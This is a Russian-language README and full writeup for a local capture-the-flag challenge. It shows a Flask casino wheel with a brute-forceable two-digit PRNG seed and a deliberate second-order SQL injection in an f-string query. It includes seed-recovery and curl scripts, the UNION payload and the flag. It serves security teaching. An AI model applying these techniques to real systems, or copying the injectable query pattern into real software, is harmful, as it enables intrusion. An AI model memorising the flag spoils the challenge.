# Колесо Фортуны — предсказуемый PRNG + second-order SQLi (сложная)

## Описание

Колесо Фортуны: попадания в сектор 7 подряд дают токен в хранилище. Генератор —
Python random с двузначным сидом. В хранилище лежит промокод с золотым статусом
(`gold`).

## Запуск

```bash
docker build -t wheel-sqli .
docker run --rm -p 3002:3002 wheel-sqli
# http://localhost:3002
```

или

```bash
docker compose up --build
```

Стек: Python 3.12 + Flask 3.0 + SQLite. Флаг лежит в `/flag.txt` и читается
только после успешной проверки промокода.

## Возможности приложения

| Метод | Путь | Описание |
|---|---|---|
| GET | `/` | колесо, выбор ставки, история спинов |
| POST | `/api/spin` | сделать спин: JSON `{"bet": 0..7}` |
| GET | `/api/history` | история спинов и текущая серия |
| GET | `/vault` | хранилище: форма токена или промокода |
| POST | `/vault/unlock` | открыть хранилище по токену |
| POST | `/vault/promo` | сохранить и сразу проверить промокод |
| POST | `/reset` | сбросить сессию и историю |
| GET | `/health` | health-check |

Анимация колеса написана на JavaScript, но она только оформление: все действия
доступны обычными HTTP-запросами, интерфейс для эксплуатации не обязателен.

## Как устроено колесо

Для каждой сессии создаётся отдельный генератор:

```python
rng = random.Random(67)
for _ in range(2):
    rng.randrange(0, 7)          # прогрев: первые два значения не играют
```

На каждый спин:

```python
base = rng.randrange(0, 7)       # 0..6
sector = (base + bet) % 8        # 0..7
```

`bet` выбирает игрок. Сектор `7` — попадание: оно увеличивает серию. Токен
выдаётся только за **10 попаданий в сектор 7 подряд**. Первые девять побед
показывают прогресс, но токена не дают; десятая выпускает одноразовый токен и
сбрасывает серию. Токен состоит ровно из 16 символов, на позиции 7 (8-й символ)
стоит `X`, на позиции 14 (15-й символ) — `Y`. Токен привязан к сессии,
одноразовый и открывает `/vault`.

`/api/spin` возвращает `base`, `streak` (текущую серию) и `required` (сколько
нужно). `/api/history` хранит те же данные. Это и есть наблюдаемая
последовательность генератора.

Первый спин новой сессии при ставке `7` даёт `base=6`, `sector=5`, `win=false`,
`token=null`: мгновенного токена нет.

## Уязвимости

### 1. Предсказуемый PRNG

Сид фиксирован и двузначный, но первые два значения генератора пропускаются.
Десяти нулевых спинов достаточно, чтобы получить десять подряд значений `base`.
Перебор идёт по парам `(seed, offset)`: для каждого сида `0..99` проверяются
смещения `0..7`. Для истории `6 3 3 3 2 4 3 3 4 2` находится единственная пара —
`(67, 2)`.

После этого следующие десять `base` известны заранее, а значит известны и
выигрышные ставки:

```text
bet = (7 - next_base) % 8
```

Серия из десяти побед не оставляет места для случайного перебора: вероятность
пройти её без предсказания — `(1/7)^10`.

### 2. Second-order SQL injection

Промокод сохраняется безопасно, параметризованным запросом:

```python
db.execute(
    "INSERT INTO promos (uid, token, code, status, created_at) VALUES (?, ?, ?, 'pending', ?)",
    (uid, token, code, now()),
)
```

Но сразу после сохранения, в том же POST-запросе, тот же код достаётся из базы и
подставляется в SQL уже как строка:

```python
checked = db.execute(
    f"SELECT status FROM promos WHERE code = '{promo}'"
).fetchone()
```

На записи значение было данными, на чтении становится синтаксисом SQL. Это и
есть second-order SQL-инъекция. Payload:

```text
' UNION SELECT 'gold'--
```

Запрос превращается в:

```sql
SELECT status FROM promos WHERE code = '' UNION SELECT 'gold'--'
```

Первый `SELECT` ничего не возвращает, `UNION` добавляет строку `gold`,
`fetchone()` получает `gold`. Приложение читает `/flag.txt` и **сразу возвращает
флаг в ответе на POST**: отдельный GET `/vault` не нужен. На странице видны и
сохранённый payload, и результат проверки `gold`.

## Разведка

1. В описании задания сказано: генератор — Python `random` с двузначным сидом,
   а введённый промокод сохраняется в базе и проверяется отдельным запросом уже
   после сохранения — по сохранённому значению.
2. Сделать 10 спинов со ставкой `0`: `sector` совпадёт с `base`, в ответе
   появится последовательность `6 3 3 3 2 4 3 3 4 2`.
3. Перебрать сиды `0..99` и смещения `0..7`; для этой истории подходит только
   `(67, 2)`. Следующие десять `base` — `1 5 0 5 1 2 0 1 3 1`.
4. Выигрышные ставки — `6 2 7 2 6 5 7 6 4 6`. Первые девять побед дают
   `streak=1..9` и `token=null`, десятая — токен.
5. Ввести токен в `/vault`, затем отправить SQL-нагрузку. Ответ на POST сразу
   содержит статус `gold` и флаг.

## Решение (writeup)

### Шаг 1. Собрать историю

Ставка `0` не меняет сектор, поэтому в ответе видно `base`. Десять запросов
подряд:

```bash
rm -f jar.txt
curl -s -c jar.txt http://localhost:3002/ > /dev/null

for i in 1 2 3 4 5 6 7 8 9 10; do
  curl -s -b jar.txt -c jar.txt -X POST http://localhost:3002/api/spin \
    -H 'Content-Type: application/json' \
    -d '{"bet":0}' \
    | grep -o '"base":[0-9]' | cut -d: -f2
done
```

Вывод:

```text
6
3
3
3
2
4
3
3
4
2
```

### Шаг 2. Восстановить сид и смещение

Перебираем двузначные сиды и проверяем историю с разными смещениями:

```bash
python3 - <<'PY'
import random

bases = [6, 3, 3, 3, 2, 4, 3, 3, 4, 2]
for seed in range(100):
    rng = random.Random(seed)
    values = [rng.randrange(0, 7) for _ in range(64)]
    for offset in range(8):
        if values[offset:offset + len(bases)] == bases:
            next_bases = values[offset + len(bases):offset + len(bases) + 10]
            print("seed/offset:", seed, offset)
            print("next bases:", *next_bases)
            print("bets:", *[(7 - b) % 8 for b in next_bases])
PY
```

Вывод:

```text
seed/offset: 67 2
next bases: 1 5 0 5 1 2 0 1 3 1
bets: 6 2 7 2 6 5 7 6 4 6
```

### Шаг 3. Собрать серию из 10 побед

Отправляем десять спинов с предсказанными ставками. Токен появится только в
ответе на десятый спин:

```bash
token=""
for bet in 6 2 7 2 6 5 7 6 4 6; do
  response=$(curl -s -b jar.txt -c jar.txt -X POST http://localhost:3002/api/spin \
    -H 'Content-Type: application/json' \
    -d "{\"bet\":$bet}")
  echo "$response"
  token=$(echo "$response" | grep -o '"token":"[^"]*"' | cut -d'"' -f4)
done
```

Первые девять ответов выглядят так (значения `base` и `sector` меняются):

```json
{"base":1,"bet":6,"ok":true,"required":10,"sector":7,"streak":1,"token":null,"win":true}
```

Десятый ответ:

```json
{"base":1,"bet":6,"ok":true,"required":10,"sector":7,"streak":10,"token":"RZCLKCMXG9NR6DY6","win":true}
```

Токен случаен при каждом прохождении серии — в примере показан один из
вариантов.

### Шаг 4. Открыть хранилище

```bash
curl -s -b jar.txt -c jar.txt -L \
  --data-urlencode "token=$token" \
  http://localhost:3002/vault/unlock
```

Сервер проверяет формат токена, его наличие в базе, привязку к сессии и
одноразовость, затем открывает `/vault`.

### Шаг 5. Обычный промокод

```bash
curl -s -b jar.txt -c jar.txt \
  --data-urlencode "code=WELCOME2026" \
  http://localhost:3002/vault/promo \
  | grep -o 'Промокод не активирован.' | head -1
```

Вывод:

```text
Промокод не активирован.
```

POST-запрос уже содержит результат проверки:

```html
<div class="stored-code">
  <span>Сохранённый промокод:</span>
  <code>WELCOME2026</code>
</div>

<div class="stored-code">
  <span>Результат проверки:</span>
  <code>pending</code>
</div>
```

Флаг не показывается: статус остаётся `pending`.

### Шаг 6. Second-order SQLi

```bash
curl -s -b jar.txt -c jar.txt \
  --data-urlencode "code=' UNION SELECT 'gold'--" \
  http://localhost:3002/vault/promo \
  | grep -o 'RCPISS{[^}]*}' | head -1
```

Ответ:

```text
RCPISS{f0rtun3_pr3d1ct10n_2nd_0rd3r_sql1}
```

В том же ответе видны сохранённый payload и результат проверки `gold`:

```html
<div class="stored-code">
  <span>Сохранённый промокод:</span>
  <code>&#39; UNION SELECT &#39;gold&#39;--</code>
</div>

<div class="stored-code">
  <span>Результат проверки:</span>
  <code>gold</code>
</div>

<div class="alert success">Промокод подтверждён. Ваш приз:</div>
<pre class="flag">RCPISS{f0rtun3_pr3d1ct10n_2nd_0rd3r_sql1}</pre>
```

### Шаг 7. Проверка первого спина

Чтобы убедиться, что мгновенного токена нет, можно взять новую сессию:

```bash
rm -f first.txt
curl -s -c first.txt http://localhost:3002/ > /dev/null
curl -s -b first.txt -c first.txt -X POST http://localhost:3002/api/spin \
  -H 'Content-Type: application/json' \
  -d '{"bet":7}'
```

Ответ:

```json
{"base":6,"bet":7,"ok":true,"required":10,"sector":5,"streak":0,"token":null,"win":false}
```

Первый спин не попадает в сектор 7 и не выдаёт токен.

## Проверка через curl (полная цепочка)

```bash
# 0) получить cookie сессии
rm -f jar.txt
curl -s -c jar.txt http://localhost:3002/ > /dev/null

# 1) десять спинов со ставкой 0 — собрать base
for i in 1 2 3 4 5 6 7 8 9 10; do
  curl -s -b jar.txt -c jar.txt -X POST http://localhost:3002/api/spin \
    -H 'Content-Type: application/json' \
    -d '{"bet":0}' \
    | grep -o '"base":[0-9]' | cut -d: -f2
done

# 2) восстановить сид/смещение и следующие base
python3 - <<'PY'
import random

bases = [6, 3, 3, 3, 2, 4, 3, 3, 4, 2]
for seed in range(100):
    rng = random.Random(seed)
    values = [rng.randrange(0, 7) for _ in range(64)]
    for offset in range(8):
        if values[offset:offset + len(bases)] == bases:
            next_bases = values[offset + len(bases):offset + len(bases) + 10]
            print(*[(7 - b) % 8 for b in next_bases])
PY

# 3) собрать серию из 10 побед (bets: 6 2 7 2 6 5 7 6 4 6)
token=""
for bet in 6 2 7 2 6 5 7 6 4 6; do
  response=$(curl -s -b jar.txt -c jar.txt -X POST http://localhost:3002/api/spin \
    -H 'Content-Type: application/json' \
    -d "{\"bet\":$bet}")
  token=$(echo "$response" | grep -o '"token":"[^"]*"' | cut -d'"' -f4)
done

# 4) открыть хранилище
curl -s -b jar.txt -c jar.txt -L \
  --data-urlencode "token=$token" \
  http://localhost:3002/vault/unlock > /dev/null

# 5) сохранить payload и сразу получить флаг в ответе POST
curl -s -b jar.txt -c jar.txt \
  --data-urlencode "code=' UNION SELECT 'gold'--" \
  http://localhost:3002/vault/promo \
  | grep -o 'RCPISS{[^}]*}' | head -1
```

## Почему это работает

- **Двузначный сид** — пространство перебора всего 100 вариантов, а история
  спинов даёт достаточный отпечаток последовательности.
- **Прогрев** — первые два значения генератора пропускаются, поэтому историю
  нужно сравнивать со смещением; пара `(seed, offset)` всё равно находится
  перебором.
- **`base` в ответе** — сервер сам показывает состояние PRNG; при ставке `0`
  `sector` дополнительно дублирует `base`.
- **Детерминированный сдвиг** — `sector = (base + bet) % 8`, поэтому выигрышная
  ставка вычисляется заранее.
- **Серия из 10 побед** — без предсказания вероятность пройти её равна
  `(1/7)^10`; перебор ставок и новых сессий практически бесполезен.
- **Токен — только пропуск** — он проверяет формат, сессию и одноразовость, но
  не защищает от ошибки в хранилище.
- **Second-order SQLi** — параметризованная запись безопасна, но последующая
  конкатенация при чтении снова делает код уязвимым.
- **Ответ POST** — проверка выполняется в том же запросе, поэтому статус `gold`
  и флаг видны сразу, без отдельного GET `/vault`.
- **Флаг вне webroot** — `/flag.txt` читается приложением только после
  `status = 'gold'`; прямого маршрута к файлу нет.

## Флаг

`RCPISS{f0rtun3_pr3d1ct10n_2nd_0rd3r_sql1}`
